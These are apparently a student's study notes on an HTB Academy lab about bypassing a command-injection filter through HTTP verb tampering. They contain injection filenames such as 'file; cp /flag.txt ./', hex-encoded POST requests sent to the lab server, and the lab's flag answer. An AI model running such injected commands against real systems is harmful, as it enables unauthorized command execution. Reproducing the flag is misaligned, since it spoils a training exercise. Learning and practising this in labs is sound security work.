# Bypassing Security Filters (HTTP Verb Tampering)

> **Module:** Web Attacks (HTB Academy, CPTS path)
> **Section:** Bypassing Security Filters
> **Status:** Read ✅ | Labs / practice: ⬜

---

## 1. Overview

- This is the **more common** type of HTTP Verb Tampering vulnerability: caused by **insecure coding**, not server config.
- Happens when the app **doesn't cover all HTTP methods** in a given functionality — commonly in **security filters** that detect malicious input.
- **Classic example:** A filter only checks `$_POST['parameter']` for injection attempts → switching the request to **GET** skips the check entirely.

---

## 2. Identify

- Target: same **File Manager** app.
- Creating a file with special characters in the name (e.g. `test;`) triggers:

```
Malicious Request Denied!
```

- This confirms the back-end has a **filter detecting injection attempts** and blocking malicious requests.
- Every normal attempt gets blocked → time to test if an **HTTP Verb Tampering** bypass works.

---

## 3. Exploit Process

### Step 1 — Change the request method
- Intercept the request in **Burp Suite**.
- Use **"Change Request Method"** to switch it to the other method (GET ↔ POST).
- Resend with the same malicious filename (`test%3B`).

### Step 2 — Confirm the filter is bypassed
- The **"Malicious Request Denied!"** message no longer appears.
- The file (`test;`) is **created successfully** → the filter only validated the original method's parameters, not the new one.

### Step 3 — Prove real impact (not just filter bypass)
- A bypassed filter alone isn't proof of exploitation — confirm the underlying vulnerability (**Command Injection**) is actually reachable.
- Use a filename designed to inject a second command:

```
file1; touch file2;
```

- Change the request method again (to the method the filter doesn't check).
- Send it.

### Step 4 — Verify
- Both **`file1`** and **`file2`** appear in the File Manager.
- This confirms **successful Command Injection**, achieved only because the **HTTP Verb Tampering bypass** let the payload skip the filter.

---

## 4. Why This Works

- The security filter was written to check input from **one specific HTTP method/source** (e.g. `$_POST`).
- The vulnerable code path that actually executes the command uses **all incoming parameters** regardless of method (e.g. via `$_REQUEST` or similar), creating a **mismatch** between what's filtered and what's used.
- Switching methods sends the payload through a path the filter **never inspects**, while the vulnerable sink still processes it.

---

## 5. Methodology Checklist (reusable)

1. Find input that triggers a **security filter / block message** with a normal payload.
2. Confirm the app is "protected" against the underlying vuln (e.g. injection) via that filter.
3. Intercept the request and **change the HTTP method**.
4. Resend the **same payload** with the new method.
5. Check if the block message disappears / request succeeds.
6. **Don't stop at filter bypass** — confirm actual exploitation of the underlying vulnerability (e.g. multi-command injection to prove command execution, not just that a weird filename was accepted).
7. Document which method the filter **does** check vs. which it **misses**.

---

## 6. Key Takeaways

- A security filter is only as strong as **every method/input source it checks** — missing even one method can fully defeat it.
- **Bypassing a filter ≠ proof of exploitation.** Always confirm the actual vulnerability (e.g. command injection) still fires.
- Using a payload that creates **two distinct, independently verifiable artifacts** (`file1`, `file2`) is a solid way to prove real command execution, not a fluke.
- This is the **insecure coding** counterpart to the Basic Auth bypass (insecure config) from the previous section — same root idea (verb inconsistency), different layer of the app.

---

## 7. Things to Revisit / Work On

- [ ] Practice this exact GET↔POST filter-bypass chain on the HTB exercise
- [ ] Try the same idea against other filtered inputs (not just filename)
- [ ] Review how `$_REQUEST` vs `$_GET`/`$_POST` differences enable this in PHP apps
- [ ] Compare this section's config/coding example to the earlier `preg_match` code sample
- [ ] Next section: HTTP Verb Tampering Prevention / Skills Assessment

---

## 8. My Notes

<!-- Add your own commands, Burp steps, and lab findings below -->

Question 1
To get the flag, try to bypass the command injection filter through HTTP Verb Tampering, while using the following filename: file; cp /flag.txt ./

### so i change the HTTP method to POST
### Then i run the command file; "cp /flag.txt" :

POST /index.php HTTP/1.1
Host: 154.57.164.78:33197
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Referer: http://154.57.164.78:33197/index.php?filename=test%3B
Upgrade-Insecure-Requests: 1
Priority: u=0, i
Content-Type: application/x-www-form-urlencoded
Content-Length: 72

filename=%66%69%6c%65%3b%20%63%70%20%2f%66%6c%61%67%2e%74%78%74%20%2e%2f

### then read the file ./flag.txt

POST /index.php HTTP/1.1
Host: 154.57.164.78:33197
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Referer: http://154.57.164.78:33197/index.php?filename=test%3B
Upgrade-Insecure-Requests: 1
Priority: u=0, i
Content-Type: application/x-www-form-urlencoded
Content-Length: 72

filename=%66%69%6c%65%32%3b%20%63%61%74%20%2e%2f%66%6c%61%67%2e%74%78%74

Answer : HTB{b3_v3rb_c0n51573n7}